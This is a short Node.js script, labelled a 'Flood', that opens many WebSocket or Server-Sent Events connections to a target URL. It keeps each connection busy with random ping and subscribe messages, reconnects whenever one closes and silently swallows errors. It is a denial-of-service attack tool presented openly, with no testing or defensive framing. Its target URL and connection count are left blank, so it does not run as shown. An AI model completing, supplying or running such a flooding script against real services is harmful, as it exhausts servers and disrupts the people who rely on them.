const WebSocket = require('ws');
const EventSource = require('eventsource');

const url = '';
const connections = ;
const isSSE = url.includes('sse') || url.includes('events');

console.log(`[${isSSE ? 'SSE' : 'WebSocket'}] Flood starting with ${connections} connections`);

for(let i = 0; i < connections; i++) {
    if (isSSE) {
        const es = new EventSource(url);
        es.onopen = () => {
            setInterval(() => {
                // Keep connection alive
            }, 5000);
        };
        es.onerror = (e) => {
            // Reconnect on error
            setTimeout(() => {
                new EventSource(url);
            }, 1000);
        };
    } else {
        const ws = new WebSocket(url);
        ws.on('open', () => {
            // Send random data periodically
            setInterval(() => {
                ws.send(JSON.stringify({
                    type: 'ping',
                    data: Math.random().toString(36).substring(7),
                    timestamp: Date.now()
                }));
            }, Math.random() * 3000 + 1000);
            
            // Send subscription messages
            setTimeout(() => {
                ws.send(JSON.stringify({
                    type: 'subscribe',
                    channels: ['updates', 'notifications', 'live-data']
                }));
            }, 500);
        });
        
        ws.on('error', () => {
            // Silently handle errors
        });
        
        ws.on('close', () => {
            // Reconnect
            setTimeout(() => {
                new WebSocket(url);
            }, Math.random() * 5000 + 1000);
        });
    }
}

console.log('All connections established. Keeping alive...');
